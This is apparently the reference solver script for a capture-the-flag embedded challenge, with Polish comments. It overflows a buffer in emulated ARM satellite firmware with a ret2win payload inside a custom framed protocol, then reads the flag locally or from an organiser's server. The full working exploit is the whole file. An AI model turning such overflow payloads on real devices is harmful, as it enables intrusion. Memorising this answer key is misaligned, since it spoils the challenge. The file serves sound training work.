#!/usr/bin/env python3
"""AERO-03 "Final Orbit" — referencyjny solver (ret2win).

Tryby:
  python3 solve.py                  — exploit LOKALNY (wlasne QEMU + chall):
      buduje payload, wysyla ramke UPLOAD_MISSION_PROFILE, czeka na sekwencje
      AUTODESTRUCT na UART0 (kanal uczestnika) i potwierdza sukces;
  python3 solve.py --remote H:P     — ten sam exploit przez bridge organizatora
      (linie hex); wyluskuje i drukuje flage z linii "FLAG ...".

Solver NIE czyta src/flag.txt i nie hardcoduje flagi — sama buduje ramki
LTCP/1 (naglowek + CRC-32/ISO-HDLC).

!!! USTRZEZENIE !!!
Stale ponizej wpisano po FINALNYM buildzie firmware na podstawie
dev/artifacts/{chall.disasm,chall.map} i sesji GDB (dev/tools/
measure_offset.py). Po KAZDEJ zmianie zrodel firmware nalezy je odswiezyc:
    make -C src build && python3 dev/tools/measure_offset.py
oraz zaktualizowac OFFSET_DO_LR / SCUTTLE_SEQ_ADDR.
"""

import argparse
import os
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import time
import zlib

# --- stale exploita (finalny build; patrz ustrzezenie wyzej) ---
OFFSET_TO_LR = 76         # od poczatku bufora profilu do zapisanego LR
SCUTTLE_SEQ_ADDR = 0x6C0  # scuttle_sequence (bit 0 = Thumb)

CMD_UPLOAD_MISSION_PROFILE = 0x00000004

MARKER = "AUTODESTRUCT SEQUENCE ARMED"


def crc32(data):
    return zlib.crc32(data) & 0xFFFFFFFF


def build_ltcp_frame(sequence, command_id, payload):
    """Ramka LTCP/1 (magic LT, wersja 1, request, LE, CRC32 bez magic)."""
    body = (bytes([0x01, 0x01])                    # wersja, typ=request
            + struct.pack("<H", sequence)          # numer sekwencji
            + struct.pack("<I", command_id)        # Command ID
            + struct.pack("<H", len(payload))      # dlugosc payloadu
            + payload)
    return b"LT" + body + struct.pack("<I", crc32(body))


def exploit_payload():
    """padding do zapisanego LR + adres scuttle_sequence z bitem Thumb."""
    return b"A" * OFFSET_TO_LR + struct.pack("<I", SCUTTLE_SEQ_ADDR | 1)


class StreamDemuxer(object):
    """Parser ramek LTCP/1 + warstwa tekstowa (linie ASCII na kanale)."""

    def __init__(self):
        self.text = bytearray()
        self.state = 0        # 0=scan, 1=got_L, 2=hdr, 3=payload, 4=crc
        self.raw = bytearray()
        self.payload_len = 0
        self.pending = bytearray()

    def feed(self, byte):
        if self.state == 0:
            if byte == 0x4C:
                self.pending = bytearray([byte])
                self.state = 1
            else:
                self.text.append(byte)
            return None
        self.pending.append(byte)
        if self.state == 1:
            if byte == 0x54:
                self.state = 2
                self.raw = bytearray()
                self.payload_len = 0
            elif byte == 0x4C:
                self.text += self.pending[:-1]
                self.pending = bytearray([0x4C])
            else:
                self.text += self.pending
                self.pending = bytearray()
                self.state = 0
            return None
        self.raw.append(byte)
        if self.state == 2:
            if len(self.raw) == 1 and byte != 0x01:
                return self._resync(byte)
            if len(self.raw) < 10:
                return None
            self.payload_len = self.raw[8] | (self.raw[9] << 8)
            if self.payload_len > 256:
                return self._resync(byte)
            self.state = 4 if self.payload_len == 0 else 3
            return None
        if self.state == 3:
            if len(self.raw) == 10 + self.payload_len:
                self.state = 4
            return None
        total = 10 + self.payload_len + 4
        if len(self.raw) < total:
            return None
        body_len = 10 + self.payload_len
        ok = struct.unpack("<I", bytes(self.raw[body_len:total]))[0] \
            == crc32(bytes(self.raw[:body_len]))
        frame = b"LT" + bytes(self.raw[:total]) if ok else None
        self.state = 0
        self.pending = bytearray()
        self.raw = bytearray()
        self.payload_len = 0
        return frame

    def _resync(self, byte):
        if byte == 0x4C:
            self.text += self.pending[:-1]
            self.pending = bytearray([0x4C])
            self.state = 1
        else:
            self.text += self.pending
            self.pending = bytearray()
            self.state = 0
        return None


def solve_local(chall, quiet=False):
    """Exploit na lokalnym QEMU; zwraca True przy pelnej sekwencji."""
    tmpdir = tempfile.mkdtemp(prefix="aero03-solve-")
    sock_path = os.path.join(tmpdir, "uart.sock")
    qemu = subprocess.Popen(
        ["qemu-system-arm", "-M", "mps2-an385", "-kernel", chall,
         "-display", "none", "-monitor", "none",
         "-chardev", "socket,id=uart0,path=%s,server=on,wait=on" % sock_path,
         "-serial", "chardev:uart0",
         "-serial", "null", "-serial", "null", "-serial", "null",
         "-serial", "null", "-no-reboot"],
        stdout=subprocess.DEVNULL, stderr=subprocess.STDOUT)
    sock = None
    try:
        deadline = time.time() + 10
        while not os.path.exists(sock_path):
            assert qemu.poll() is None and time.time() < deadline
            time.sleep(0.05)
        sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        sock.settimeout(0.2)
        sock.connect(sock_path)

        demux = StreamDemuxer()
        banner = bytearray()
        while MARKER.encode() not in banner:
            try:
                chunk = sock.recv(4096)
            except socket.timeout:
                continue
            if not chunk:
                break
            for b in chunk:
                demux.feed(b)
            banner += demux.text
            demux.text.clear()
            if b"LTCP/1 READY" in bytes(banner):
                break
        if not quiet:
            print("[+] urzadzenie: %s"
                  % bytes(banner).decode("ascii", "replace").strip()
                  .replace("\r\n", " | "))

        sock.sendall(build_ltcp_frame(0x50C7, CMD_UPLOAD_MISSION_PROFILE,
                                      exploit_payload()))
        # czekamy na PELNA sekwencje (do CORE TERMINATED) — nie tylko marker
        deadline = time.time() + 8
        seen = bytearray()
        while time.time() < deadline:
            try:
                chunk = sock.recv(4096)
            except socket.timeout:
                if b"CORE TERMINATED" in bytes(seen):
                    break
                continue
            if not chunk:
                break
            for b in chunk:
                demux.feed(b)  # odpowiedz (jesli bylaby) = ramka; tekst nas interesuje
            seen += demux.text
            demux.text.clear()
            if b"CORE TERMINATED" in bytes(seen):
                time.sleep(0.15)  # dokolekcjonuj reszte linii
                try:
                    tail = sock.recv(4096)
                    for b in tail:
                        demux.feed(b)
                    seen += demux.text
                    demux.text.clear()
                except socket.timeout:
                    pass
                break
        text = bytes(seen).decode("ascii", "replace")
        if not quiet:
            for line in text.strip().splitlines():
                print(">>> %s" % line if line.startswith("AUTO")
                      else "[+] %s" % line)
        ok = (MARKER in text
              and "SATELLITE TERMINATION IN T-03" in text
              and "CORE TERMINATED" in text)
        if not quiet:
            print("[=] exploit %s" % ("SUKCES — sekwencja autodestrukcji "
                                       "uruchomiona" if ok else "nie powiodl sie"))
        return ok
    finally:
        if sock is not None:
            sock.close()
        qemu.terminate()
        try:
            qemu.wait(timeout=5)
        except subprocess.TimeoutExpired:
            qemu.kill()
        shutil.rmtree(tmpdir, ignore_errors=True)


def solve_remote(host, port, quiet=False):
    """Exploit przez bridge; zwraca flage (str) albo None."""
    sock = socket.create_connection((host, port), timeout=15)
    sock.settimeout(10)
    try:
        buf = b""
        while buf.count(b"\n") < 2:
            chunk = sock.recv(4096)
            if not chunk:
                raise RuntimeError("bridge zamknal polaczenie (banner)")
            buf += chunk
        if not quiet:
            print("[+] bridge: %s"
                  % buf.decode("ascii", "replace").strip()
                  .replace("\n", " | "))
        sock.sendall(build_ltcp_frame(0x50C8, CMD_UPLOAD_MISSION_PROFILE,
                                      exploit_payload()).hex().encode()
                     + b"\n")
        data = b""
        deadline = time.time() + 15
        while time.time() < deadline:
            try:
                chunk = sock.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            data += chunk
            if b"FLAG " in data:
                break
        for line in data.decode("ascii", "replace").splitlines():
            if line.startswith("FLAG "):
                flag = line.split(" ", 1)[1].strip()
                if not quiet:
                    print("[=] FLAGA: %s" % flag)
                return flag
        if not quiet:
            print("[=] nie otrzymano flagi (odpowiedz: %r)" % data[:120])
        return None
    finally:
        sock.close()


def main(argv=None):
    here = os.path.dirname(os.path.abspath(__file__))
    parser = argparse.ArgumentParser(
        prog="solve.py", description="AERO-03 referencyjny solver (ret2win)")
    parser.add_argument("--chall",
                        default=os.path.join(here, "..", "challenge", "chall"),
                        help="firmware ELF dla trybu lokalnego")
    parser.add_argument("--remote", metavar="HOST:PORT", default=None,
                        help="exploit na instancji organizatora")
    parser.add_argument("-q", "--quiet", action="store_true")
    args = parser.parse_args(argv)

    if args.remote:
        host, _, port = args.remote.partition(":")
        if not host or not port.isdigit():
            parser.error("--remote wymaga HOST:PORT")
        flag = solve_remote(host, int(port), quiet=args.quiet)
        return 0 if flag else 1

    if not os.path.isfile(args.chall):
        print("brak firmware: %s" % args.chall, file=sys.stderr)
        return 2
    return 0 if solve_local(args.chall, quiet=args.quiet) else 1


if __name__ == "__main__":
    sys.exit(main())
